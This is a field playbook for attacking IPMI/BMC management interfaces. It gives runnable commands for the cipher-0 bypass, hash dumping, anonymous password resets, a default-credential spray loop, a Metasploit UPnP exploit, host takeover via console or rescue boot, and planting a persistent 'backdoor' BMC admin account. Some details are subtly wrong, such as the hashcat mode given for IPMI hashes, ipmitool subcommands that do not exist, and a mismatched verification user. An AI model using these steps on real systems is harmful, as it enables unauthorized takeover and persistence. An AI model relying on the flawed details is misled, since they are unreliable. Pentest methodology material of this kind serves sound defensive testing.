# IPMI Pentest Field Playbook (623/UDP/TCP)

## Scope & Target Profile

- IPMI (Intelligent Platform Management Interface) is a BMC-level management plane that runs independent of the host OS and power state. It stays reachable when the OS is crashed, powered off, or misconfigured.
- Default transport: 623/UDP (Rakp/Asf) and sometimes 623/TCP. Related ports: 161/UDP (SNMP traps), 1900/UDP (SSDP on some Supermicro BMC firmware), 80/443 (web UI), 22 (SSH on some BMCs).
- Key components you interact with: BMC microcontroller, ICMB/IPMB internal buses, IPMI SEL logs, and serial-over-LAN (SoL).
- Preconditions for every technique below: network reachability to the BMC on 623, and `ipmitool` or Metasploit available on the test host. Linux tooling install: `apt-get install ipmitool`.

## Enumeration

**When to use:** First phase of every BMC engagement — confirm the service exists, is IPMI, and what version it speaks before attempting any authentication path.

Numbered actions:

1. UDP sweep of the target range (primary probe for 623):
   ```
   nmap -n -p 623 10.0.0.0/24
   nmap -n -sU -p 623 10.0.0.0/24
   ```
2. Read the IPMI version with Metasploit:
   ```
   use auxiliary/scanner/ipmi/ipmi_version
   ```
3. Read the version with an nmap NSE script:
   ```
   nmap -sU --script ipmi-version -p 623 10.10.10.10
   ```
4. Cross-check the vendor/firmware via Shodan: query `port:623` and record `product`, `version`, and `banner` per asset.
5. Record results per BMC: IPMI version (1.5 vs 2.0), username namespace, and whether the web UI (80/443) exposes the same or a weaker auth model.

| Signal | Meaning | Next step |
|---|---|---|
| `ipmi-version` returns 2.0 | RAKP hash retrieval and cipher-0 paths apply | Run cipher-0 and dumphash scans |
| `ipmi-version` returns 1.5 | RAKP absent; cipher-0 and legacy auth only | Test cipher 0 / null session |
| SSDP banner on 1900 | Supermicro firmware with Intel SDK UPnP 1.3.1 | Test libupnp overflow |
| Port 623 closed but 443 open | Web BMC UI only | Test UI for default creds / auth bypass |

## Cipher Type 0 Authentication Bypass

**When to use:** Target runs IPMI 2.0 and you need unauthenticated (or any-password) access. This is a protocol-design flaw present in essentially all IPMI 2.0 implementations (HP, Dell, Supermicro, and others) — not a version-patched CVE, so vendor patch level does not mitigate it.

Numbered actions:

1. Confirm the flaw with the Metasploit scanner:
   ```
   use auxiliary/scanner/ipmi/ipmi_cipher_zero
   ```
2. Enumerate accounts with any credentials accepted:
   ```
   ipmitool -I lanplus -C 0 -H 10.0.0.22 -U root -P root user list
   ```
3. Reset a known account's password:
   ```
   ipmitool -I lanplus -C 0 -H 10.0.0.22 -U root -P root user set password 2 abc123
   ```
4. Verify by re-listing users and by authenticating with the new password using normal cipher negotiation (no `-C 0`):
   ```
   ipmitool -I lanplus -H 10.0.0.22 -U ADMIN -P abc123 user list
   ```
5. If the target refuses `-C 0`, downgrade the interface: `-I lan` (RMCP+). Note the interface and username in your report either way.

## IPMI 2.0 RAKP Hash Retrieval

**When to use:** Cipher 0 is closed but the target still speaks IPMI 2.0 RAKP+ — you want salted password hashes for offline cracking rather than a live reset. Requires IPMI 2.0 and a reachable RAKP session.

Numbered actions:

1. Run the Metasploit module:
   ```
   use auxiliary/scanner/ipmi/ipmi_dumphashes
   ```
2. Set `RHOSTS`, `OUTPUT_PATH`, and (if the module requests) the target username list; the module returns salted MD5/SHA1 hashes per existing user.
3. Crack offline with hashcat/john using the salt format the module printed:
   ```
   hashcat -m 2500 hashfile.txt wordlist.txt
   ```
4. Note the impact in the report: retrieved hashes are equivalent to credentials, and RAKP hash exposure also enables offline brute force of the administrator account.

## Anonymous / Null Session Authentication

**When to use:** The BMC ships with a default "anonymous" account (empty username, empty password) enabled by default on many BMCs. Confirm and then use it to reach named accounts.

Numbered actions:

1. Test the null session and list accounts:
   ```
   ipmitool -I lanplus -H 10.0.0.97 -U '' -P '' user list
   ```
2. Reset a named account's password through the anonymous session:
   ```
   ipmitool -I lanplus -H 10.0.0.97 -U '' -P '' user set password 2 newpassword
   ```
3. Confirm the account name from the `user list` output before resetting — the second field of the target command is the user ID, not the username.
4. Log the BMC as "anonymous-authenticated access" separately from "cipher 0" in the findings, since the root cause and fix differ (disable anonymous vs. force cipher suite negotiation).

## Default Credential Brute Force

**When to use:** The BMC is not vulnerable to cipher 0 or null session, but you have a vendor/firmware fingerprint and want to test common and static default credentials. Legal scope and a rate limit are assumed; keep attempts low and targeted.

Numbered actions:

1. Build the candidate list from the vendor fingerprint. HP iLO randomizes its default password at manufacture, so username enumeration must precede any password attempt for iLO; other vendors use static defaults.
2. Attempt with `ipmitool` per credential pair:
   ```
   ipmitool -I lanplus -H 10.0.0.10 -U ADMIN -P ADMIN user list
   ipmitool -I lanplus -H 10.0.0.10 -U admin -P admin user list
   ipmitool -I lanplus -H 10.0.0.10 -U root -P calvin user list
   ipmitool -I lanplus -H 10.0.0.10 -U ADMIN -P PASSW0RD user list
   ipmitool -I lanplus -H 10.0.0.10 -U root -P changeme user list
   ipmitool -I lanplus -H 10.0.0.10 -U ADMIN -P changeme user list
   ```
3. Automate the sweep against confirmed hosts:
   ```
   for ip in $(cat bmc_hosts.txt); do for pair in ADMIN:ADMIN admin:admin root:calvin ADMIN:PASSW0RD root:changeme ADMIN:changeme; do u=${pair%%:*}; p=${pair##*:}; ipmitool -I lanplus -H $ip -U $u -P $p user list 2>/dev/null && echo "HIT $ip $u $p"; done; done
   ```
4. Stop on first success per host; do not continue spraying a compromised BMC.

| Vendor / product | Typical username | Typical password | Note |
|---|---|---|---|
| Dell iDRAC | root | calvin | Static default, frequently untouched |
| IBM IMM | ADMIN | PASSW0RD | Zero, not letter O |
| Fujitsu iRMC | admin | admin | Static default |
| Supermicro IPMI 2.0 | ADMIN | ADMIN | Static default |
| Supermicro IPMI 2.0 | root | changeme | Alternate |
| Oracle / Sun ILOM | root | changeme | Alternate |
| ASUS iKVM BMC | admin | admin | Static default |
| HP iLO | root (or found) | factory-random 8 chars | Not brute-forceable; find it on the label/asset record |

## Supermicro Clear-Text Password Storage

**When to use:** You already have code execution on the Supermicro BMC (e.g. via KVM shell, or after gaining BMC shell access) and want to recover other stored credentials. Precondition: shell on the BMC firmware, not on the managed host.

Numbered actions:

1. Dump the password block:
   ```
   cat /nv/PSBlock
   ```
2. Dump the alternate store:
   ```
   cat /nv/PSStore
   ```
3. Extract credential entries and map them back to BMC accounts with:
   ```
   ipmitool user list
   ```
4. Treat recovered values as live credentials for the BMC, the managed host, and any service that reuses them.

## Supermicro SSDP / libupnp Overflow

**When to use:** Target is a Supermicro BMC exposing SSDP on UDP/1900 and running Intel SDK for UPnP Devices 1.3.1 (per Rapid7's "Unplug, Don't Play" research). Precondition: the SSDP listener must be present on 1900 and the firmware must be pre-patch.

Numbered actions:

1. Confirm the listener:
   ```
   nmap -n -sU -p 1900 10.0.0.10
   ```
2. Test the module:
   ```
   use exploit/multi/upnp/libupnp_ssdp_overflow
   ```
3. Set `RHOSTS` and run; successful exploitation yields root on the BMC.
4. Post-exploitation: enumerate BMC accounts and pivot to the host.
   ```
   ipmitool -I lanplus -H 10.0.0.10 -U <user> -P <pass> user list
   ```
5. Verify firmware patch status on the target and report the exact vulnerable firmware revision.

## Host Access Through the BMC

**When to use:** You have authenticated BMC administrative access and need to touch the managed host's disk or console. Reboot-based methods disrupt the host, so prefer the non-reboot path when a logged-in console exists.

Numbered actions:

1. Inventory BMC console capabilities before touching the host: KVM (video/USB redirect), serial-over-LAN, and virtual media.
2. Non-disruptive path — if the physical or serial console is already logged in, take it over via KVM or SoL:
   ```
   ipmitool -I lanplus -H 10.0.0.10 -U <user> -P <pass> sol activate
   ```
   ```
   ipmitool -I lanplus -H 10.0.0.10 -U <user> -P <pass> kvm
   ```
3. Disruptive path — reboot into a root shell through GRUB by appending `init=/bin/sh` to the kernel command line (requires console/serial redirection enabled on the BMC).
4. Disruptive path — attach an ISO as virtual CD-ROM and boot a rescue disk:
   ```
   ipmitool -I lanplus -H 10.0.0.10 -U <user> -P <pass> remote medium default
   ```
5. With a rescue shell, mount the host's root filesystem and modify it (add an account, plant a scheduled task, or extract data).
6. Report every reboot-based action explicitly as service-disrupting.

## Backdooring the BMC from the Host

**When to use:** You have root on the managed host and want persistent presence at the BMC layer, surviving OS reinstalls. Preconditions: `ipmitool` present on the host, BMC driver support enabled (`ipmi_si` / `ipmi_intf` — check `/proc/ipmi` or `dmesg | grep ipmi`), and local BMC access.

Numbered actions:

1. Confirm local BMC access and enumerate existing accounts:
   ```
   ipmitool user list
   ```
2. Create the account:
   ```
   ipmitool user set name 4 backdoor
   ipmitool user set password 4 backdoor
   ipmitool user priv 4 4
   ```
3. Verify the new account and its privilege level:
   ```
   ipmitool user list
   ```
4. Expected end state: a new row with the chosen ID, `Callin true`, `Link false`, and `Priv ADMINISTRATOR`.
5. This path needs no BMC authentication when the host driver is used — document it as a host-to-BMC trust-boundary failure.

## Reporting Notes

- Record each BMC separately: IPMI version, cipher-0 status, null-session status, RAKP hash retrievability, default credential hit, SSDP presence, and firmware revision.
- Separate findings by root cause: protocol-design flaw (cipher 0), weak configuration (anonymous session, default credentials), information disclosure (RAKP hashes, clear-text password store), and firmware vulnerability (libupnp).
- Note remediation per cause: disable anonymous account, force cipher suite negotiation, rotate credentials, patch BMC firmware, disable SSDP/UPnP, and restrict 623 access to a management VLAN with ACLs.
